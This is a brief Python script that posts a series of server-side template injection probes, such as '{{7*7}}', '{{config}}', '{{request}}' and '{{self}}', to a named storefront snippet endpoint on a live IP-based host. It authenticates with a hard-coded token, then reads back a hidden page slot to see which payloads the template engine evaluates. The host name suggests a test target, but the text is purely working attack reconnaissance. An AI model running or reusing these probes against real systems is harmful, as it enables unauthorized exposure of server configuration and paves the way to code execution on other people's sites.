import json, re, requests
T="http://hardtest.51.79.220.125.nip.io"; TOK="e28172ee1d1ec178e6fcc4eface222c91f8854e066b031cc"
H={"X-Storefront-Token":TOK}
tests=["A{{7*7}}B","A{{ 7*7 }}B","A{{7+7}}B","A{{7}}B","A{{'x'}}B","A{{config}}B",
       "A{%if 1%}YES{%endif%}B","A${7*7}B","A{7*7}B","A<b>HI</b>B","A{{7*'7'}}B",
       "A{{range(3)}}B","A{{lipsum}}B","A{{request}}B","A{{self}}B"]
for t in tests:
    requests.post(T+"/api/storefront/snippet", headers=H, json={"snippet":t}, timeout=10)
    h=requests.get(T+"/store", timeout=10).text
    m=re.search(r'custom-slot" hidden aria-hidden="true">(.*?)</div>', h, re.S)
    print(f"{t!r:26} -> {m.group(1)!r if m else 'NO SLOT'}")
